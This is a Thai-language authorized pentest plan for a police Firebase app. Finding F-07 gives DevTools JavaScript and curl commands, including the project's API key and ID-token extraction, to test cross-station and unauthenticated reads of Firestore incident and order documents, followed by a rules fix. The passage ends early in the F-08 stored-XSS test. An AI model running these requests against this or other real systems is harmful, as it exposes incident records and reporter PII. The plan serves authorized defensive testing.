
**วัตถุประสงค์:** พิสูจน์ (หรือหักล้าง) ว่าผู้ใช้สิทธิ์ต่ำ (PATROL_MOBILE / DUTY_20) ของ "สถานี A" — หรือผู้ที่ไม่ได้ล็อกอินเลย — สามารถอ่านเอกสาร incident (?o=<incidentId>) หรือ order (?k=<orderId>) ของ "สถานี B" ได้โดยรู้เพียง object id ซึ่งจะแสดงว่า firestore.rules ไม่ได้บังคับ station-scoping ที่ระดับ get-rule (ละเมิด NFR-21). เป้าหมายเชิงป้องกัน: find -> fix (ที่ firestore.rules) -> re-verify ก่อน production

**เงื่อนไขก่อนทดสอบ (Preconditions):**
- บัญชีทดสอบสิทธิ์ต่ำที่อาจารย์จัดให้ (role = PATROL_MOBILE หรือ DUTY_20) สังกัด "สถานี A" และผ่านอนุมัติแล้ว (active:true) เพื่อให้ล็อกอินเข้าแอปได้
- ทราบ object id ที่ยืนยันแล้วว่า "มีอยู่จริง" อย่างน้อย 1 ค่าของ "สถานี B" (คนละสถานีกับบัญชีทดสอบ): incident id รูปแบบ INC-XXXXXX (สำหรับ ?o=) และ/หรือ order id (สำหรับ ?k=) — ต้องเป็นข้อมูลชุดทดสอบที่อาจารย์ seed ไว้ และยืนยันการมีอยู่จริงผ่านบัญชีสิทธิ์สูงหรือจากอาจารย์ก่อน เพื่อ (ก) เลี่ยง PII ของเคสจริง และ (ข) กัน false negative จาก id ที่ไม่มีจริง
- มี object id ของ "สถานี A" (สถานีตัวเอง) อย่างน้อย 1 ค่าที่ยืนยันว่ามีจริง ไว้ทำ positive control ทั้งทาง SDK และ REST เพื่อพิสูจน์ว่าชื่อ collection / id / วิธีอ่าน / รูป URL ถูกต้อง
- ทราบ (หรือจะค้นหาจากซอร์ส) ชื่อ collection จริงของ incident และ order และ "ชื่อ field ที่เก็บสังกัดสถานี" ในเอกสารนั้น (อาจเป็น station, stationId, stationCode, unitCode, unitId — อาจไม่ตรงกับ field บน users/{uid})
- Chrome ที่เปิด DevTools ได้ และใช้โปรไฟล์/incognito สะอาดใหม่เพื่อตัดปัญหา Firestore local cache (IndexedDB)
- หนังสืออนุญาตจากอาจารย์ และทำภายในขอบเขต/กรอบเวลาที่ได้รับอนุญาตเท่านั้น

**เครื่องมือ:**
- Chrome DevTools — Console (รัน compat SDK v10.12.2: firebase.firestore(), firebase.auth().currentUser), Network tab (ดู WebChannel ไป firestore.googleapis.com — ดูหมายเหตุใน step ว่า SDK ใช้ Listen/Write channel ไม่ใช่ REST GET สวยๆ), Sources (อ่านซอร์สสาธารณะ orders.js / center191.js / rtm-firebase.js)
- curl.exe — บน Windows PowerShell ต้องใช้ curl.exe (ไม่ใช่ alias curl ที่เป็น Invoke-WebRequest) หรือรันใน Git Bash; ใช้สำหรับ REST read ที่ตัดปัญหา SDK cache
- (ตัวเลือก) Burp Suite Repeater — ยิง REST ทั้งแบบมี/ไม่มี Authorization header และเก็บหลักฐานอย่างเป็นระบบ
- ไม่จำเป็นต้องใช้ Firebase Emulator ในการทดสอบนี้ (ใช้ก็ต่อเมื่อทดสอบ fix ใน rules ภายหลัง)

**ขั้นตอน:**

**1. ล็อกอินด้วยบัญชีสิทธิ์ต่ำของสถานี A แล้วยืนยันตัวตน/สิทธิ์ผ่าน Console (baseline) เพื่อให้แน่ใจว่ากำลังทดสอบจากมุมผู้ใช้สิทธิ์ต่ำจริง**

```js
// รันใน DevTools Console บน https://police-rtm62-cr.web.app/ ขณะล็อกอินด้วยบัญชีสิทธิ์ต่ำ
// หมายเหตุ: นี่คือ compat SDK => snapshot.exists เป็น 'property' (ไม่ใช่ method exists())
const u = firebase.auth().currentUser;
console.log('uid:', u && u.uid, 'email:', u && u.email);
if (!u) throw new Error('ยังไม่ได้ล็อกอิน: ล็อกอินบัญชีสิทธิ์ต่ำก่อน');
const me = await firebase.firestore().collection('users').doc(u.uid).get();
console.log('my profile:', me.data());  // คาดหวัง role = PATROL_MOBILE/DUTY_20, station = สถานี A
```

_ผลที่ควรเห็น:_ เห็น role เป็นสิทธิ์ต่ำ และ station = สถานี A ยืนยันว่าเรากำลังทดสอบจากบัญชีที่ "ไม่ควร" เห็นข้อมูลสถานีอื่น

**2. ค้นหาชื่อ collection + path ของ document ที่ deep link โหลด และชื่อ field สังกัดสถานีในเอกสารนั้น แล้วทำ positive control ทาง SDK (อ่าน id สถานีตัวเองให้ได้ก่อน)**

```bash
// (a) หาชื่อ collection จากซอร์สสาธารณะ: DevTools > Sources
//     - orders.js: ค้น k= / getParam('k') -> ดู .collection('<name>').doc(id) ที่โหลด order (น่าจะ forcePlan หรือ collection เฉพาะ)
//     - center191.js / rtm-firebase.js: ค้น o= หรือ INC- -> ดู .collection('<name>').doc(id) ที่โหลด incident (น่าจะ stationInbox)
//     - สังเกตชื่อ field สังกัดสถานีในเอกสาร (station / stationId / stationCode / unitCode / unitId) ไว้ใช้ตีความและใช้ในขั้น fix
// (b) Positive control ผ่าน SDK: อ่าน id ของสถานีตัวเอง
const db = firebase.firestore();
const own = await db.collection('<incidentsCollection>').doc('<OWN_STATION_INCIDENT_ID>').get();
console.log('OWN exists:', own.exists, own.data());
// (c) ยืนยัน path ผ่าน Network tab: compat SDK ใช้ WebChannel => มองหา request ไป
//     'firestore.googleapis.com/.../google.firestore.v1.Firestore/Listen/channel' (ไม่ใช่ GET /documents/... สวยๆ)
//     document path จะอยู่ใน request payload (POST body) ของ Listen channel ไม่ใช่ใน URL
```

_ผลที่ควรเห็น:_ อ่าน doc สถานีตัวเองได้ (exists:true + data) => ยืนยันชื่อ collection ถูก, id มีจริง, .get() ใช้งานได้ ทำให้ "permission-denied" ในขั้นถัดไปมีความหมายชัดเจน (denial จริง ไม่ใช่ id ผิด)

**3. Positive control ผ่าน REST: อ่าน id ของสถานีตัวเองด้วย ID token ของบัญชีสิทธิ์ต่ำ เพื่อพิสูจน์ว่ารูป URL/collection/id ถูกต้อง ก่อนตีความ 403/404 ในขั้นข้ามสถานี**

```bash
// 1) Console: ดึง ID token (ถือเป็นความลับ อายุ ~1 ชม.) — getIdToken(true) บังคับ refresh
const t = await firebase.auth().currentUser.getIdToken(true); copy(t); console.log('token length:', t.length);
// 2) curl.exe (PowerShell) หรือ Git Bash — วาง token ลงใน <ID_TOKEN> (พิมพ์บรรทัดเดียว)
curl.exe -s -w "\nHTTP %{http_code}\n" -H "Authorization: Bearer <ID_TOKEN>" "https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/<incidentsCollection>/<OWN_STATION_INCIDENT_ID>?key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc"
```

_ผลที่ควรเห็น:_ คาดหวัง HTTP 200 + JSON ที่มี key "fields" ของ doc สถานีตัวเอง => พิสูจน์ว่า URL/collection/id/การส่ง Bearer token ถูกต้องทั้งหมด ดังนั้น 403 หรือ 404 ที่เจอในขั้นข้ามสถานี/ไม่ล็อกอินจะมีความหมาย (ถ้าขั้นนี้ไม่ได้ 200 แปลว่ารูปคำสั่งผิด ต้องแก้ก่อน ห้ามเดินต่อ)

**4. ใช้บัญชีสิทธิ์ต่ำของสถานี A พยายามอ่านเอกสารของ "สถานี B" ตรงๆ ด้วย object id ผ่าน SDK (read-only)**

```js
const db = firebase.firestore();
// Incident (?o=)
try {
  const s = await db.collection('<incidentsCollection>').doc('<STATION_B_INCIDENT_ID>').get();
  console.log('INCIDENT exists:', s.exists, 'data:', s.data());
} catch (e) { console.log('INCIDENT DENIED:', e.code, e.message); }
// Order (?k=)
try {
  const s2 = await db.collection('<ordersCollection>').doc('<STATION_B_ORDER_ID>').get();
  console.log('ORDER exists:', s2.exists, 'data:', s2.data());
} catch (e) { console.log('ORDER DENIED:', e.code, e.message); }
```

_ผลที่ควรเห็น:_ ช่องโหว่ = ได้ข้อมูลเอกสารสถานี B (exists:true + fields เช่น ชื่อผู้แจ้ง/เบอร์/พิกัด/callsign). ปลอดภัย = throw FirebaseError code 'permission-denied'. ระวัง: exists:false (ไม่ throw) = rules อนุญาตอ่านแต่ id ไม่มีจริง -> ไม่ใช่ทั้งสองอย่าง ให้กลับไปยืนยัน id สถานี B

**5. ทวนผลด้วย REST โดยใช้ ID token ของบัญชีสิทธิ์ต่ำ (ตัดปัญหา SDK cache และเก็บหลักฐานเป็นระบบ)**

```bash
// ใช้ <ID_TOKEN> เดิมจากขั้น positive control (ถ้าหมดอายุให้ดึงใหม่ด้วย getIdToken(true))
curl.exe -s -w "\nHTTP %{http_code}\n" -H "Authorization: Bearer <ID_TOKEN>" "https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/<incidentsCollection>/<STATION_B_INCIDENT_ID>?key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc"
// ทำซ้ำกับ order โดยเปลี่ยนเป็น <ordersCollection>/<STATION_B_ORDER_ID>
```

_ผลที่ควรเห็น:_ ช่องโหว่ = HTTP 200 + JSON มี key "fields" ของเคสสถานี B. ปลอดภัย = HTTP 403 status PERMISSION_DENIED. *สำคัญ*: HTTP 404 NOT_FOUND = คลุมเครือ (อาจเป็น rules อนุญาตอ่านแต่ id ไม่มีจริง หรือ rules ปฏิเสธ doc ที่ไม่มี) ไม่ถือเป็นหลักฐาน "ปลอดภัย" -> กลับไปยืนยันว่า id สถานี B มีจริง (ผ่านบัญชีสิทธิ์สูง) แล้วทดสอบใหม่

**6. ทดสอบแบบไม่ล็อกอินเลย (ไม่ส่ง Authorization header) — กรณีร้ายแรงที่สุด; apiKey เป็นเพียงตัวระบุโปรเจกต์ ไม่ใช่การยืนยันตัวตน**

```bash
// ไม่มี header Authorization ใดๆ (บรรทัดเดียว) — ?key= คือ API key ที่ระบุโปรเจกต์เท่านั้น
curl.exe -s -w "\nHTTP %{http_code}\n" "https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/<incidentsCollection>/<STATION_B_INCIDENT_ID>?key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc"
// ทำซ้ำกับ order:
curl.exe -s -w "\nHTTP %{http_code}\n" "https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/<ordersCollection>/<STATION_B_ORDER_ID>?key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc"
```

_ผลที่ควรเห็น:_ ช่องโหว่ร้ายแรงสุด = HTTP 200 + "fields" (อ่านได้โดยไม่ต้องล็อกอิน => rules เปิด read สาธารณะ). ปลอดภัย = HTTP 403 PERMISSION_DENIED. HTTP 404 = คลุมเครือ (ตามหมายเหตุขั้นก่อน) ไม่ใช่หลักฐานปลอดภัย. อย่าเผลอส่ง Bearer token ในขั้นนี้ มิฉะนั้น 200 จะไม่ใช่หลักฐาน unauthenticated

**7. ยืนยันว่าช่องโหว่เข้าถึงได้ผ่านลิงก์จริงที่แชร์ในกลุ่ม LINE (ระดับ UI) โดยเปิดลิงก์สถานี B ในเซสชันบัญชีสิทธิ์ต่ำ — ใช้เป็นหลักฐานประกอบ ไม่ใช่หลักฐานชี้ขาด**

```js
# เปิดในเบราว์เซอร์ (โปรไฟล์สะอาด) ที่ล็อกอินด้วยบัญชีสิทธิ์ต่ำของสถานี A:
https://police-rtm62-cr.web.app/?o=<STATION_B_INCIDENT_ID>
https://police-rtm62-cr.web.app/?k=<STATION_B_ORDER_ID>
```

_ผลที่ควรเห็น:_ ช่องโหว่ = หน้าเว็บ render รายละเอียดเคส/คำสั่งของสถานี B (รวม PII). ปลอดภัย = error/หน้าว่าง/"ไม่มีสิทธิ์". *เตือน*: UI gate ไม่ใช่ security control — ถ้า UI ไม่โชว์ ก็ยังต้องยึดผลชั้น Firestore (ขั้น SDK/REST) เป็นข้อสรุป เพราะข้อมูลที่รั่วอยู่ที่ชั้นข้อมูล ไม่ใช่ชั้นหน้าจอ


**❌ ผลเมื่อมีช่องโหว่:** บัญชีสิทธิ์ต่ำของสถานี A (หรือแม้แต่ผู้ใช้ที่ไม่ได้ล็อกอิน) อ่านเอกสาร incident/order ของสถานี B ได้โดยรู้แค่ object id: SDK คืน exists:true พร้อม fields (ไม่ throw permission-denied), REST คืน HTTP 200 พร้อม key \"fields\", และ/หรือ UI แสดงรายละเอียดเคส/คำสั่งของสถานีอื่น (รวม PII เช่น ชื่อผู้แจ้ง เบอร์โทร พิกัด). นี่คือ IDOR/BOLA ที่ชั้น firestore.rules และละเมิด NFR-21 (จำกัดตามสถานี). กรณีอ่านได้ตั้งแต่ไม่ล็อกอิน (HTTP 200 โดยไม่มี Authorization header) = รุนแรงสุด แปลว่า read-rule เปิดสาธารณะ (allow read: if true)

**✅ ผลเมื่อปลอดภัย:** การอ่าน id สถานี B ถูกปฏิเสธทุกช่องทาง: SDK โยน FirebaseError code 'permission-denied'; REST ทั้งแบบใช้ ID token สิทธิ์ต่ำและแบบไม่ล็อกอินคืน HTTP 403 PERMISSION_DENIED; UI ไม่แสดงข้อมูลสถานี B — ขณะที่ทั้ง positive control ทาง SDK และทาง REST (id สถานีตัวเอง) ยังอ่านได้ปกติ (exists:true / HTTP 200). แปลว่า firestore.rules บังคับ station-scoping ถูกต้องตาม NFR-21. (จำไว้: permission-denied / HTTP 403 = ปลอดภัย; แต่ HTTP 404 เพียงอย่างเดียวไม่ใช่ข้อสรุปว่าปลอดภัย ต้องยืนยัน id ก่อน)

**หลักฐานที่ต้องเก็บ:**
- สกรีนช็อต Console ขั้นที่ 1 (role + station ของบัญชีทดสอบ) เพื่อพิสูจน์ว่าเป็นสิทธิ์ต่ำ/สถานี A — ปิดบัง uid และ email บางส่วน
- สกรีนช็อต positive control ทั้งทาง SDK (ขั้น 2) และทาง REST (ขั้น 3, แสดงบรรทัด HTTP 200) วางคู่กับผลข้ามสถานี เพื่อให้เห็นว่า denial/404 มีความหมาย
- ผลขั้นที่ 4 (Console: exists + data หรือ DENIED+code), ขั้นที่ 5 และ 6 (curl: ทั้งบรรทัด HTTP status และบอดี้ JSON) — ปิดทับ PII ทั้งหมดด้วยแถบดำ (ชื่อผู้แจ้ง เบอร์โทร ที่อยู่/พิกัด เลขบัตร ชื่อ จนท.) เหลือไว้พอพิสูจน์ว่าเป็น doc ของสถานี B (เช่นค่า field สังกัดสถานี และ doc id)
- URL deep link ที่ใช้ (ขั้นที่ 7) — ตรวจว่าไม่มี token อยู่ใน URL ก่อนแคปเจอร์
- บันทึก timestamp, บัญชี/สถานีที่ใช้, และ id ที่ทดสอบ (ถ้าเป็นเคสจริง ให้ปิดบางส่วนของ id ในรายงานเผยแพร่)
- คำเตือน PII: ห้ามเก็บ PII ของเหยื่อจริงแบบไม่ปิดบัง; ใช้ชุดข้อมูลทดสอบที่อาจารย์ seed; ลบไฟล์ HAR/response ที่มี ID token หรือ PII ทันทีหลังทำเสร็จ (ID token = Bearer credential อายุ ~1 ชม.)

**🧹 การคืนค่า (Cleanup):** PoC นี้เป็น READ-ONLY ทั้งหมด (มีแค่ .get() / HTTP GET / การเปิดลิงก์) ไม่มีการเขียน แก้ หรือลบข้อมูลใดๆ ใน Firestore จึงไม่ต้องกู้คืนข้อมูล. หลังทดสอบให้: (1) sign out บัญชีทดสอบ เพื่อตัดการใช้งาน session/ID token ทันที; (2) ลบไฟล์ response/HAR และล้างประวัติ Repeater ใน Burp ที่มี ID token หรือ PII; (3) ถือ ID token เป็นความลับ (หมดอายุ ~1 ชม. แต่ให้ sign out เพื่อตัดทันที) อย่า commit/วางลง repo หรือรายงาน; (4) ถ้าเปิด deep link ในเบราว์เซอร์ ให้ล้าง site data / ปิด incognito เพื่อล้าง Firestore local cache (IndexedDB). ขอบเขต: ห้ามทำ enumeration/เดา id จำนวนมาก (mass/brute/DoS) — ใช้ id สถานี B ที่ได้รับอนุญาตเพียงไม่กี่ค่าก็พอพิสูจน์ช่องโหว่ authz แล้ว

**⚠️ กับดัก False-Positive/Negative:** กับดักและข้อควรระวัง (เรียงตามความสำคัญ): (1) \"ไม่พบเอกสาร\" != \"ถูกบล็อก\": ถ้าใช้ id ผิด/ไม่มีจริง SDK คืน exists:false (ซึ่งคือ success) ไม่ใช่ permission-denied — ต้องใช้ id สถานี B ที่ยืนยันแล้วว่ามีจริง และอาศัย positive control (ขั้น 2+3) การันตีวิธีอ่าน. หลักการ Firestore: ถ้า rules ปฏิเสธจะได้ permission-denied เสมอไม่ว่า doc จะมีหรือไม่ -> denial ไม่ยืนยันว่ามี doc; แต่ถ้าได้ data = เข้าถึงได้แน่นอน. (2) HTTP 404 บน REST = คลุมเครือ ไม่ใช่ \"ปลอดภัย\": 404 NOT_FOUND หมายถึง rules อนุญาตให้อ่านแล้วแต่ doc id นั้นไม่มีจริง (= rules อาจเปิดกว้าง!) หรือ rules ปฏิเสธ doc ที่ไม่มี — ต้องยืนยัน id ก่อน; เฉพาะ 403 PERMISSION_DENIED เท่านั้นที่แปลว่าปลอดภัย, 200+fields เท่านั้นที่แปลว่าช่องโหว่. (3) station field-name mismatch: เอกสาร incident/order อาจเก็บสังกัดด้วย field ชื่ออื่น (stationId/stationCode/unitCode/unitId) ไม่ตรงกับ field บน users/{uid} — ต้องอ่านชื่อ field จริงจากซอร์ส ทั้งเพื่อตีความข้อมูลและเพื่อเขียน rule แก้ให้เทียบ field ที่ถูกต้อง มิฉะนั้น fix จะพลาด. (4) Cache หลอกตา: ถ้าเคยเปิด doc สถานี B ด้วยบัญชีสิทธิ์สูงในเบราว์เซอร์เดียวกัน Firestore อาจมี local cache (IndexedDB) ทำให้ SDK ดูเหมือนอ่านได้ — ทดสอบในโปรไฟล์/incognito ใหม่ และยึดผล curl (REST) เป็นผลชี้ขาด เพราะ REST ไม่แตะ cache. (5) apiKey ไม่ใช่ auth: ในขั้น \"ไม่ล็อกอิน\" ต้องไม่มี header Authorization เลย (?key= เป็นแค่ตัวระบุโปรเจกต์) — ถ้าเผลอใส่ Bearer token ไว้ HTTP 200 จะไม่ใช่หลักฐาน unauthenticated. (6) get vs list/query: rules อาจอนุญาต get เดี่ยวแต่ปฏิเสธ list — ต้องทดสอบ path \"get doc เดี่ยว\" ที่ deep link ใช้จริง (doc().get() / GET /documents/<coll>/<id>) ไม่ใช่ query ทั้ง collection มิฉะนั้นอาจสรุป \"ปลอดภัย\" ผิด. (7) UI gate ไม่ใช่ security control: ถ้าเปิด ?o= แล้วเด้ง login หรือหน้าโล่ง อย่าเพิ่งสรุปปลอดภัย — ต้องยืนยันที่ชั้น Firestore เสมอ. (8) Network tab ไม่โชว์ REST GET สวยๆ: compat SDK ใช้ WebChannel (google.firestore.v1.Firestore/Listen/channel) doc path อยู่ใน POST body ไม่ใช่ URL — อย่าตกใจว่าหา GET /documents/... ไม่เจอ ให้ค้น collection จากซอร์สแทน. (9) field-level ไม่ช่วย: NFR-21 ให้ DEPUTY_CMDR เห็นทั้งจังหวัดแต่ callsign-only (ไม่มี PII) แต่ Firestore read เป็น all-or-nothing ต่อ doc จึงกรอง PII ด้วย rules อย่างเดียวไม่ได้ — ถ้าสิทธิ์ต่ำ/ข้ามสถานีได้ทั้ง doc รวม PII = IDOR ชัด; และแม้เป็น role ระดับจังหวัดถ้าได้ PII เต็มก็เป็นช่องโหว่. (10) เป็นคนละ finding: การที่ client เขียน users/{uid}.set({role,active,station}) ตอน signup เป็นปัญหา write-rule/privilege คนละประเด็น และ center191.js ไม่เรียก esc() เป็นปัญหา XSS/output-encoding คนละประเด็น — F-07 นี้โฟกัสเฉพาะ read authz ของ incident/order เท่านั้น

**🛠️ เชื่อมกับการแก้ไข:** แก้ที่ firestore.rules (ไม่ใช่โค้ด client — เพราะไม่มี backend และ orders-ui.js/center191.js จะ render อะไรก็ตามที่อ่านได้). เปลี่ยนเงื่อนไข allow get ของ collection incident และ order จาก `if true` หรือ `if request.auth != null` (กว้างเกินไป) ให้ต้อง \"ล็อกอิน + ตรงสถานี หรือเป็น role ที่อนุญาต\" โดยเทียบ field สังกัดสถานีที่ \"ชื่อถูกต้องจริงของเอกสารนั้น\" (ตรวจจากซอร์สก่อน; สมมติในตัวอย่างว่าชื่อ field คือ station):\\n\\nfunction signedIn() { return request.auth != null; }\\nfunction me() { return get(/databases/$(database)/documents/users/$(request.auth.uid)).data; }\\n\\nmatch /<incidentsCollection>/{id} {\\n  allow get: if signedIn() && (\\n      resource.data.station == me().station ||\\n      me().role in ['STATION_CMD','DEPUTY_CMDR','CENTER_191','ADMIN']\\n  );\\n  allow list: if false;   // ปิด query ทั้ง collection\\n  allow write: if false;  // คุมแยกต่างหาก (เป็นอีก finding)\\n}\\n// ใช้รูปแบบเดียวกันกับ <ordersCollection>/{id} และเปลี่ยน resource.data.station ให้ตรงชื่อ field จริง (stationId/stationCode/unitCode ฯลฯ ถ้าต่าง)\\n\\nหมายเหตุ (ก) ควรเช็ค active ของผู้อ่านด้วย (me().active == true) เพื่อสอดคล้อง FR-106. (ข) การ get() users ภายใน rules มีค่าใช้จ่าย 1 read ต่อการประเมิน — ยอมรับได้สำหรับ access control.\\n\\nสำหรับ NFR-21 ที่ DEPUTY_CMDR ต้องเห็นทั้งจังหวัดแต่ callsign-only (ไม่มี PII): Firestore read เป็น all-or-nothing ต่อ document — rules คืน doc บางส่วนไม่ได้ จึงต้องแก้ด้วย data model: แยก PII ออกเป็น subcollection/doc แยก (เช่น incidents/{id}/pii/{d}) ที่อ่านได้เฉพาะ same-station หรือ STATION_CMD ขึ้นไป ส่วน parent doc เก็บเฉพาะข้อมูลระดับ callsign ที่ให้ระดับจังหวัดอ่านได้ แล้วตั้ง rules บน subdoc ให้บังคับ station-scoping. จากนั้น deep link จะเปิดเผยเฉพาะ parent (ไม่มี PII) ต่อ role ระดับจังหวัด. re-verify: รัน PoC นี้ซ้ำ (หรือ Firebase Emulator + rules unit test) ให้ได้ permission-denied/403 ทุกช่องทาง ขณะ positive control ยังผ่าน. (ปัญหา esc()/output-encoding เป็นคนละ finding)

**📝 บันทึกจากการรีวิว (adversarial):** สรุปสิ่งที่แก้จากฉบับร่างและเหตุผล: (1) ปรับ confidence จาก \"medium-high\" -> \"medium\": หลักฐานทั้งหมดเป็น client-side ซึ่งชี้นำแต่ไม่พิสูจน์ว่า read-rule เปิดกว้าง เพราะยังไม่เคยเห็น firestore.rules เลย — การมี deep link ไม่ได้แปลว่า read ไม่ถูกจำกัด. (2) เพิ่มขั้น \"REST positive control\" (อ่าน id สถานีตัวเองด้วย ID token -> คาดหวัง 200) เพื่อพิสูจน์รูป URL/collection/id/การส่ง Bearer ก่อน แล้ว 403/404 ในขั้นข้ามสถานีและไม่ล็อกอินจึงจะตีความได้. (3) แก้ตรรกะสถานะ HTTP ให้ถูก: ชี้ชัดว่า HTTP 404 NOT_FOUND = คลุมเครือ ไม่ใช่ \"ปลอดภัย\" (อาจแปลว่า rules อนุญาตอ่านแต่ id ไม่มีจริง) — เฉพาะ 403 PERMISSION_DENIED = ปลอดภัย, 200+fields = ช่องโหว่; เพิ่มทั้งใน expected และ falsePositiveNotes. (4) เพิ่มกับดัก \"station field-name mismatch\": เอกสาร incident/order อาจใช้ชื่อ field สังกัดสถานีต่างจาก users/{uid} (stationId/stationCode/unitCode/unitId) — ต้องยืนยันชื่อ field จริงจากซอร์ส ทั้งเพื่อตีความและเพื่อให้ rule แก้เทียบ field ถูกตัว. (5) แก้ข้อสังเกต Network tab: compat SDK ใช้ WebChannel (Firestore/Listen/channel) ไม่ใช่ REST GET สวยๆ — ฉบับร่างบอกให้ \"ดู doc path ใน Network\" ซึ่งทำให้เข้าใจผิด; path อยู่ใน POST body ของ Listen channel ให้ค้น collection จากซอร์สแทน. (6) ยืนยันว่า compat SDK ใช้ snapshot.exists เป็น property (ถูกต้องตามฉบับร่าง ไม่ใช่ method) และ copy()/getIdToken() ใช้ได้; เพิ่ม getIdToken(true) บังคับ refresh. (7) ย้ำว่า read-only + cleanup ครบ และระบุขอบเขตห้าม enumeration. (8) เพิ่มหมายเหตุ scope: finding นี้แยกจากปัญหา client-side write (signup set role/active เอง) และปัญหา esc()/XSS ของ center191.js ซึ่งเป็นคนละ finding. ข้อจำกัด: ชื่อ collection จริงของ incident/order ยังไม่ทราบแน่จาก facts (รายการ collection ที่ให้ — users, roster, forcePlan, forceMonths, teamRoster, inviteCodes, audit, photos, config — ไม่มี orders/incidents ตรงๆ; incident น่าจะอยู่ใน stationInbox ที่ center191.js เรนเดอร์ ส่วน order อาจอยู่ใน forcePlan หรือ collection เฉพาะ) PoC จึงออกแบบ discover-first ด้วย placeholder <incidentsCollection>/<ordersCollection>. งานนี้เป็นการเขียนเอกสารล้วน ไม่ได้รัน/เรียกเครื่องมือใดกับ police-rtm62-cr หรือ firestore.googleapis.com ตามข้อกำหนดความปลอดภัย; ความเชื่อมั่นต้องยืนยันด้วยการรันจริงที่ชั้น Firestore โดยผู้ทดสอบที่ได้รับอนุญาต

---

## F-08 — Stored XSS ผ่าน output encoding ที่ไม่สม่ำเสมอ (center191.js render ข้อมูลสาย 191 / stationInbox เข้า innerHTML โดยไม่เรียก esc(); orders-ui.js interpolate ${station} ดิบ)

| | |
|---|---|
| **ความรุนแรง** | 🟠 High |
| **ประเภท** | Stored / Persistent Cross-Site Scripting (XSS) — CWE-79 |
| **ความมั่นใจ** | medium — "sink ไม่ถูก escape" = สูงจากหลักฐานโค้ด (center191.js เรียก esc() 0 ครั้งขณะสร้าง workspace.innerHTML จาก call data; orders-ui.js interpolate ${station} ดิบ). แต่ "exploitability จริง" = medium เพราะยังไม่ยืนยันสองเรื่องจากฝั่ง client ล้วน: (1) มี Content-Security-Policy บรรเทาหรือไม่ (2) free-text ที่ผู้โจมตีจริง/ผู้แจ้งสาย 191 ภายนอกควบคุมได้ ไหลไปถึง sink ของ center191.js จริงหรือไม่ ต้องยืนยันด้วยการ render + DOM inspection |

**วัตถุประสงค์:** พิสูจน์ว่า free-text ที่ผู้ใช้สิทธิ์ต่ำ (หรือฟอร์มรับแจ้งสาย 191 ของผู้แจ้งเหตุภายนอก) บันทึกลง Firestore ถูกนำไป render เข้า innerHTML โดยไม่ถูก HTML-escape จึงทำให้ payload ที่ "เก็บไว้" ทำงานเป็นสคริปต์ในเบราว์เซอร์ของผู้บังคับบัญชา/ศูนย์ 191 ที่เปิดดู (stored XSS → ยึด session ของผู้มีสิทธิ์สูง). ทดสอบด้วย record ทดสอบ 'TEST-F08' + payload ไม่อันตราย (local marker, no cookie read, no exfil) แล้วลบทิ้งทุกครั้ง

**เงื่อนไขก่อนทดสอบ (Preconditions):**
- บัญชีทดสอบที่อาจารย์จัดให้ 1 บัญชี สิทธิ์ต่ำสุดที่ 'เขียน' ข้อมูลซึ่งเป็น sink ได้ เช่น PATROL_MOBILE ที่สร้าง incident/order ได้ หรือช่องทางกรอกข้อมูลรับแจ้งสาย 191 (ผู้โจมตีจริงอาจเป็นผู้แจ้งเหตุภายนอกที่ควบคุม free-text)
- บัญชีทดสอบสิทธิ์สูง 1 บัญชี (STATION_CMD / DEPUTY_CMDR / CENTER_191) สำหรับเปิดดู stationInbox/incident เพื่อดูว่า payload ทำงานในฝั่ง 'เหยื่อ' — ถ้ามีบัญชีเดียวก็เปิดด้วยบัญชีเดิมได้ แต่หลักฐานอ่อนกว่า (ไม่พิสูจน์ cross-user)
- ทั้งสองบัญชีต้องอยู่ในสถานี/ขอบเขตที่มองเห็น record ทดสอบเดียวกัน (สอดคล้อง NFR-21); เลือก 'สถานีทดสอบ' ที่ตกลงกับอาจารย์ ไม่ใช่สถานีจริงที่มีงานเดินอยู่ เพื่อไม่รบกวนงานจริง
- Chrome + DevTools เข้าถึงหน้าแอปที่ login แล้ว (firebase.firestore() / firebase.auth() เรียกได้ใน console; SDK เป็น compat v10.12.2)
- มีหนังสืออนุญาตจากอาจารย์ และตกลงล่วงหน้าว่าจะใช้เฉพาะ record ที่ชื่อขึ้นต้น 'TEST-F08' และลบทิ้งหลังทดสอบ

**เครื่องมือ:**
- Chrome DevTools Console (หลัก) — ใช้ firebase.firestore()/firebase.auth() ที่ SDK compat เปิดไว้ในหน้าเพจ
- หน้า UI ของแอปเอง (ฟอร์มรับแจ้งสาย 191 / ช่อง note ของ order) — ช่องทางเก็บ payload ที่ faithful ที่สุด เพราะไหลผ่าน code path จริงที่ center191.js จะ render
- DevTools > Network — ตรวจ Content-Security-Policy response header และยืนยันชื่อ collection จริงจาก Firestore Listen/Write channel
- curl — (ทางเลือก) อ่านย้อน Firestore REST เพื่อ cross-check ว่าเก็บดิบ; ระวัง trap เรื่อง auth (ดู falsePositiveNotes)
- Firebase Emulator Suite (ทางเลือก) — จำลอง rules/sink ออฟไลน์ถ้าต้องการไม่แตะระบบจริงเลย

**ขั้นตอน:**

**1. ยืนยันบริบท: login ด้วยบัญชีทดสอบสิทธิ์ต่ำ แล้วเช็คว่าเป็นบัญชีทดสอบจริง (ไม่ใช่เจ้าหน้าที่จริง) และดู role/station/unitId/unitCode ของตัวเอง**

```js
// DevTools Console (หน้าแอปที่ login แล้ว)
const u = firebase.auth().currentUser;
console.log('uid=', u && u.uid, 'email=', u && u.email);
const me = await firebase.firestore().collection('users').doc(u.uid).get();
console.log('me=', JSON.stringify(me.data()));
```

_ผลที่ควรเห็น:_ เห็น uid/email ของบัญชีทดสอบ, role = สิทธิ์ต่ำ (เช่น PATROL_MOBILE), station/unitId/unitCode = สถานีทดสอบ — ยืนยันว่าอยู่ในขอบเขตที่ได้รับอนุญาต. จดชื่อ field ขอบเขต (station vs unitId vs unitCode) ไว้ เพราะ incident/order อาจใช้ field คนละชื่อกับ users (ดู falsePositiveNotes)

